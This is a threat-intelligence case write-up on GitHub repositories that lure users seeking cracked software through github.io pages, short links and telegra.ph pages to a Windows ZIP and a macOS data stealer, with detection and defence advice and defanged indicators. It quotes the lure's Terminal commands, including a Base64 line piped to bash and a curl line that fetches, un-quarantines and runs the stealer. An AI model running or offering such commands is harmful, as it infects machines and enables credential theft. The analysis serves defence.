# GitHub Pages Redirect Chains Keep Software Piracy Lures Out of the README

Category: infrastructure-setup-patterns  
Published: 2026-11-29  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/github-lure-page-hops

The GitHub repositories in this case appear to offer a free copy of paid software or a game trainer, and the README holds a link where other lures have a command to paste. The link opens a web page, and the download or the command is one or two steps further on. On one route, a page for macOS offers a command that ends in a data stealer if you run it. Going by its code, the stealer asks for the password and copies the keychain, browser data and certain files.

A scanner that looks only for commands in the README would probably miss these repositories, and on 2026-12-27 the indicator list had 4,274 of them.

![hand\-drawn diagram of two routes from a github repository to a download host\, a zip file and a macos data stealer](images/8b6d03e44e7b.png)

*The two routes as the pages\, scripts and code describe them\. The command on the December hosts was not seen\, and no stealer server was contacted*

## The lure

I found the first of these repositories in November 2026 and opened them in an isolated machine. The one below offers an Acrobat PDF editor, and its "PowerShell Quick Install" section has a button that says "Get instructions", and no command.

![github readme for an acrobat pdf editor with a powershell instruction button marked in red](images/6624844cd21b.png)

*README of a lure repository\, captured 2026\-11\-29\. The marked button says \"Get instructions\"\, and the picture does not show where it goes*

The second one uses the name of the backup program Acronis, and its topics say "cracked" and "free download". On the day of the capture, most of its files had last been changed 27 days earlier, but `index.html` had been changed the day before. GitHub Pages normally shows a file with that name as the front page of a site, so I read the change as an update of the next page in the chain.

![github file list with index\.html marked and a list of topics such as acronis\-cracked marked](images/5dd736ab0fd5.png)

*A second lure repository\, captured 2026\-11\-29\. \(1\) The web page file\, last changed a day before the capture\. \(2\) Topics that offer a cracked copy*

On this route the link in the README goes to a `github.io` page on the same account. The page below, from a repository that offers a gameplay enhancer for a video game, shows a countdown to a redirect and says that the button can be used if the redirect does not start.

![dark web page with a download button and the words redirecting in 1 second marked in red](images/4bf92c3e3367.png)

*GitHub Pages site of a lure repository on 2026\-11\-29\, with a grey box over the account name\. The picture does not show the host it leads to*

On the earlier repositories, this page sets `activation-gateway[.]com` or `activation-gateway[.]cc` as its download address. A much larger group from December uses five newer hosts and is described under Infrastructure.

## Short links

On the second route, two of the repositories link to a `share.google` short link, which leads to a page on `telegra.ph`, a free publishing service. That page has one link for Windows and one for macOS.

![telegra\.ph page titled setup center with the windows and macos links marked](images/ea1e891e82c6.png)

*The telegra\.ph page behind the short link\, captured 2026\-12\-07\. \(1\) Leads to the ZIP file on GitLab\. \(2\) Leads to the page with the macOS command*

The Windows link gives a ZIP file of about 100 MB hosted on GitLab. The copy downloaded in an isolated virtual machine was not unpacked for this case, but its file list shows one Windows program, two text files and one other large file. A Windows installer from the same route was read later and is described in [fake-desktop-app-share-links](../fake-desktop-app-share-links/).

The macOS link opens a second `telegra.ph` page, which tells people to open Terminal and paste this line, shortened here in the middle:

```
echo "Installing..." && echo 'ZWNobyAi[...]RvbmUhIg==' | base64 -d | bash && echo "Done!"
```

The quoted part is Base64, a way to write any text with plain letters and digits. Decoded, it is a second command, and `bash` runs it at once.

![cyberchef with a base64 step\, the encoded input and the decoded curl command](images/28fd4c2ddf71.png)

*The encoded text from the macOS page\, decoded in CyberChef\. The second step only defangs the address\, which is marked in the output*

The decoded command downloads a script from `toolset17[.]tools` and runs it, and on 2026-12-07 that script was a single line:

```
cd $TMPDIR && curl -O hxxps://toolset17[.]tools/qgiaes9ohm1xnpo2 && xattr -c qgiaes9ohm1xnpo2 && chmod +x qgiaes9ohm1xnpo2 && ./qgiaes9ohm1xnpo2
```

The line saves a program in the temporary folder, clears its extended attributes, where macOS keeps the mark for downloaded files, makes it executable and starts it.

On the same day, one request that looked like a browser got a different and longer script, which was not checked a second time. Going by its code, that script stops before it would unpack anything, and my guess is that it is there for people who open the address to check it.

## The payload

The program that this line fetches, retrieved and read without running it, is a data stealer for macOS. Its decoded configuration holds four servers, and its code uses that list to send data out and to fetch more programs.

The program shows a false System Settings box that asks for the password. It copies the keychain, where macOS keeps passwords, and collects browser data along with Notes and Telegram data, while a small AppleScript inside the program collects files from Desktop, Documents and Downloads.

![code editor with applescript lines that list files on desktop\, in documents and in downloads](images/2c776e6e854a.png)

*Lines 15 to 28 of the AppleScript in the macOS program\, set again in an editor from its decoded text\. The program file is gone\, and the pink notes are mine*

The script takes only files that lie directly in those three folders and have one of 11 file types, such as `docx`, `xlsx`, `pdf` and `kdbx`, and it stops at a total of 5 MB. The program then uploads what it collected.

The program can also replace the Ledger wallet app and show a false error message, and it downloads a second program and adds a startup entry, `~/Library/LaunchAgents/com.hlpr.agent.plist`, probably to run it. Discord and a list of crypto wallets are named in the program too, but the code that would copy that data was not read.

## Infrastructure

### Download hosts

The pages of the first route change their download address. On 2026-11-26 such pages used `activation-suite[.]xyz` and `unlock-tool[.]cc`, and by 2026-11-29 one of two such pages pointed at `activation-gateway[.]com` and the other at `activation-gateway[.]cc`. A public scan from 2026-11-27 shows that Cloudflare already had a malware warning on `activation-gateway[.]cc/update/ps-release`.

![urlscan result page with the scanned address and a suspected malware warning marked](images/6557e010571a.png)

*Public urlscan\.io scan of 2026\-11\-27\. \(1\) The scanned address\, not defanged in the picture\, so don\'t open it\. \(2\) The malware warning from Cloudflare*

All four names were registered between 2026-10-30 and 2026-11-26. On 2026-12-11 only `activation-gateway[.]com` among them still answered with an address, `150.241.66[.]246`, and by 2026-12-22 the other three were on hold, so their names no longer lead anywhere. The registry record of `activation-gateway[.]cc` still showed the hold on 2026-12-24.

![registration record with the registration date and the client hold status marked](images/d68c3e602faf.png)

*Registry record of activation\-gateway\[\.\]cc on 2026\-12\-24\. \(1\) The registration date\. \(2\) Client hold\, which takes the name out of the DNS*

### December

Five more download hosts appeared in December 2026. `verify-node[.]cc`, `verify-unlock[.]cc`, `bot-protect[.]cc` and `verify-security[.]cc` were registered through NameSilo, and no registrar was recorded for `verify-js[.]cc`. The page files of the December repositories carry an encoded script that opens a page on one of the five hosts. In the files read for the first three of these hosts, it covers the page with a screen that asks you to copy a PowerShell command.

| Host | Registered | December repositories recorded for it on 2026-12-27 |
|---|---|---|
| `verify-node[.]cc` | 2026-12-09 | 2,169 |
| `verify-unlock[.]cc` | 2026-12-15 | 1,175 |
| `bot-protect[.]cc` | 2026-12-09 | 744 |
| `verify-security[.]cc` | 2026-12-25 | 82 |
| `verify-js[.]cc` | not recorded | 87 |

On 2026-12-26, the pages of 952 repositories that were already in the list, 9 of them recorded in November, opened `verify-js[.]cc`, and each had opened another host when it was added.

Three more repositories in the list took another way. In November their pages opened `unlock-tool[.]cc` and then `activation-gateway[.]com`, and since 2026-12-04 they open `cmd[.]bot-checker[.]cc`. They are not counted in the table.

![flow chart from 4\,257 repositories to five hosts](images/2041a3cf0f75.png)

*The December repositories by the host recorded for their page\, counted on 2026\-12\-27*

On `verify-node[.]cc`, `verify-unlock[.]cc` and `bot-protect[.]cc` the page asks you to verify before a command is unlocked. When I loaded them, `verify-unlock[.]cc` and `verify-node[.]cc` answered from the same server address with the same human check. Public scans from two different days show one template on both, with another brand on the check box, and a different template on `bot-protect[.]cc`.

![three web pages side by side that ask to verify before a command is shown](images/80dce521e8d6.png)

*The human checks on three of the five December hosts\, cropped from public urlscan\.io scans\. The first two share a template\, and the third differs*

The two addresses in those scans were the next pivot on urlscan.io:

```
page.ip:"57.129.159[.]50"
page.ip:"51.161.177[.]225"
```

On 2026-12-22 the searches showed both names on both addresses. `bot-protect[.]cc` was behind an anti-bot check, and a scan of 2026-12-21 shows it on `185.7.214[.]205`. Earlier, on 2026-12-12, public scans had both `bot-protect[.]cc` and `verify-node[.]cc` on `85.193.69[.]72`. Unrelated names use these last two addresses too, so an address alone is a weak match.

On 2026-12-22 `bot-protect[.]cc` used the name servers `onyx[.]limerence[.]at` and `willow[.]limerence[.]at`, which hosts in [encrypted-powershell-kit](../encrypted-powershell-kit/) also used. It is not known whether these name servers belong to a provider or to the actor.

A load of `verify-js[.]cc` in an isolated machine on 2026-12-26 answered with a captcha page from `51.254.208[.]172`, the server address that `verify-unlock[.]cc` and `verify-node[.]cc` answered from. Public scans of 2026-12-25 show `verify-security[.]cc` there too, with the same captcha script and logo as `verify-node[.]cc` and `verify-unlock[.]cc`, and later that day the name no longer resolved. Neither its page nor a command behind it was seen. Unrelated names answer from this address too, so the address alone is a weak match.

### Accounts

The 4,257 December repositories belong to 4,237 accounts, so nearly every account has only one of them. For 1,138 of the accounts the creation date is recorded, from repositories added to the list between 2026-12-24 and 2026-12-27, and 763 of those accounts are from before 2026, while the four hosts with a recorded registration date were registered in December 2026.

![bar chart of account creation years from 2013 to 2026\, highest in 2026 with 375](images/729b2863dedf.png)

*Accounts behind the December repositories by year of creation\, for the 1\,138 of 4\,237 with a recorded date\, added between 2026\-12\-24 and 2026\-12\-27*

Old accounts would fit accounts taken from other people, but they can also be bought or kept for later, and the other accounts may look different. It is not known whether the accounts were made for this, and an owner may be a victim. At least 20 of the repositories are forks, whose owners may only have copied a lure. The count is not complete, because the search reached only part of the repositories without stars, and not every site was checked to be online.

### Stealer servers

The four servers in the stealer's configuration are `lewokodwqko[.]icu`, `shopguoerve[.]pro`, `dfsjfisafosdikfos[.]info` and `isosissisisossfiof[.]com`. The first was registered on 2026-07-09 and the last on 2026-08-19. A public scan of the last one from 2026-11-26 shows a login page with the title "MioLab" and the Russian word for login, but whether that is the name of the stealer is not known.

![screenshot of a dark login page named miolab access with its page title below](images/5afd23ce3e9b.png)

*Public urlscan\.io scan of isosissisisossfiof\[\.\]com\, 2026\-11\-26\. \(1\) The name on the login page\. \(2\) The page title with the Russian word for login*

The hash of that page makes a better pivot than the names, and this is the search on urlscan.io, by the hash of the main document:

```
hash:325a997f6fb1ef2d97af7afbe11f5250240c8aa84bf77c4ccb8a73b832d30e39
```

On 2026-12-22 its results included scans of all four stealer servers, and of `kweokdqlwpldpqldpqldq[.]com`, `owqkoqoqoqoqoqqoqoo[.]info`, `wdqoqwdkoqdw[.]info` and `196.251.107[.]171`, with the same main document byte for byte. These three domains and one address are in the indicator list with the role "host with the same page", and the match alone does not show that they delivered anything. Programs like this can be rented, so the servers do not show who runs the repositories.

### Reach

No figure was found for how many people downloaded the ZIP file or ran the macOS command. The closest one is the public view counter of the `telegra.ph` page for macOS, which stood at 7,211 views since May 2026 when it was read on 2026-12-07. Most of those views came before November 2026, and `toolset17[.]tools` was registered on 2026-11-01, so they probably predate the command shown above.

The counter shows page loads, and one person or a researcher can account for several of them. The view count of the `telegra.ph` page before it is given in [fake-desktop-app-share-links](../fake-desktop-app-share-links/), which shares the `share.google` link.

On 2026-12-17, 13 of the 14 repositories recorded in November were online, with between 1 and 11 stars each, but a star does not show that anyone followed the link. GitHub shows page views only to people with write access to a repository.

## Recap

1. The repository offers paid software or a game trainer, and its README has a link and no command.
2. On the first route the link opens a `github.io` page on the same account.
3. That page leads to a download host, and the names changed within days in November.
4. The December hosts put a human check or a captcha in front, and no PowerShell command behind it was seen.
5. On the second route a `share.google` link and a `telegra.ph` page lead to a ZIP file for Windows or a Terminal command for macOS.
6. The macOS command downloads a script from `toolset17[.]tools`, and the script downloads and starts the data stealer.

The hosts are easy to replace, so also look for the chain itself, from a README without a command to a `github.io` page or a short link and from there to a command.

## Detection

The first four rows come from the repositories, pages and ZIP file list recorded in isolated machines. The rest come from reading the code of the macOS program, which was never run.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| A software or trainer README with no command that links to a page on the same account | The GitHub repository README | A link to the account's own `github.io` page, which sets `activation-gateway[.]com` or `activation-gateway[.]cc` as its download address |
| A README that sends you through a short link | The GitHub repository README | A `share.google` short link that leads to a `telegra.ph` page and then to a ZIP file of about 100 MB on GitLab |
| A ZIP file from the share-link route | The file list of the downloaded ZIP | One Windows program, two text files and one other large file |
| A macOS command offered on the share-link route | The macOS page linked from the `telegra.ph` page | A command that downloads a script from `toolset17[.]tools`, which downloads a program and starts it |
| A false password prompt | The Mac's screen | A box made to look like System Settings that asks for the password |
| Saved passwords and personal data taken | The keychain, browser data, Notes, Telegram data and certain files in Desktop, Documents and Downloads | Copied and uploaded, as written in the program's code |
| The wallet app swapped | The Ledger wallet app | Can be replaced by the program, as written in its code |
| A second program set to start | macOS startup entries | A new startup entry, `~/Library/LaunchAgents/com.hlpr.agent.plist`, probably to run a second program it downloads. The program also shows a false error message |
| Outbound connections to the stealer's servers | Network logs | Any of the four servers listed with the indicators |

## Defense

**If you ran the macOS command**

- Take the Mac off the network, and assume that the passwords in its keychain, its browser data, Notes, Telegram data and certain files from Desktop, Documents and Downloads were copied.
- From a different device that you trust, change the passwords that were saved on that Mac.
- If you use a Ledger wallet, do not trust the Ledger app on that Mac, since the program can replace it.
- Treat the Mac as compromised, because the program downloads a second program and adds a startup entry.

**If you downloaded the ZIP file**

- Delete it without opening it, and do not run the Windows program inside it.

**For defenders**

- Block the hosts in the indicator list and search for past connections to them, including the four servers from the stealer's configuration. A connection to a host with the role "host with the same page" does not by itself show that a computer was infected.
- Treat a free software or trainer repository whose README links to a `github.io` page or a `share.google` short link as a warning sign, because a check that looks only for commands in the README would probably miss it.
- Treat a page that asks people to paste a command into a Mac terminal to get free software as a warning sign, and tell users the same.

## Unknowns

Nothing was installed or run for this case, and the ZIP file was not unpacked. The macOS program was read without running it, so none of its behaviour was observed, and the code that would copy Discord or wallet data was not read. None of the four stealer servers was contacted.

For the December group I read the page files on GitHub, and neither the command that follows the human check nor any malware file was seen, so what these five hosts deliver is not known. The pictures of the lure pages do not show where each page led.

This case is separate from [windows-defender-cc-lure-repos](../windows-defender-cc-lure-repos/) because the route to the download is different. It does not claim that one operator runs both these repositories and the README-command lures, and it is not attributed to anybody.

## Notes

- The `linked_to` column of `indicators.csv` gives, for each repository where it was recorded, the host its page led to when it was looked at.
- The registration dates of the download hosts are listed with each host.
- The four servers from the macOS program are listed as kit evidence, and they do not show who runs the repositories.
- The rows with the role "host with the same page" are also kit evidence, and they rest only on the page match described under Infrastructure.

## Indicators

You can find all 4302 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `lewokodwqko[.]icu` | domain | stealer command-and-control host |
| `shopguoerve[.]pro` | domain | stealer command-and-control host |
| `dfsjfisafosdikfos[.]info` | domain | stealer command-and-control host |
| `isosissisisossfiof[.]com` | domain | stealer command-and-control host |
| `activation-suite[.]xyz` | domain | lure page download host |
| `unlock-tool[.]cc` | domain | lure page download host |
| `activation-gateway[.]com` | domain | lure page download host |
| `activation-gateway[.]cc` | domain | lure page download host |
| `toolset17[.]tools` | domain | lure page download host |
| `verify-unlock[.]cc` | domain | lure page download host |
| `bot-protect[.]cc` | domain | lure page download host |
| `verify-node[.]cc` | domain | lure page download host |
| `verify-security[.]cc` | domain | lure page download host |
| `verify-js[.]cc` | domain | lure page download host |
| `kweokdqlwpldpqldpqldq[.]com` | domain | host with the same page |
| `196.251.107[.]171` | IP address | host with the same page |
| `owqkoqoqoqoqoqqoqoo[.]info` | domain | host with the same page |
| `wdqoqwdkoqdw[.]info` | domain | host with the same page |

The 4274 lure repositories are listed only in [indicators.csv](indicators.csv). 10 e-mail addresses are listed only in [indicators.csv](indicators.csv), because they may belong to victims.
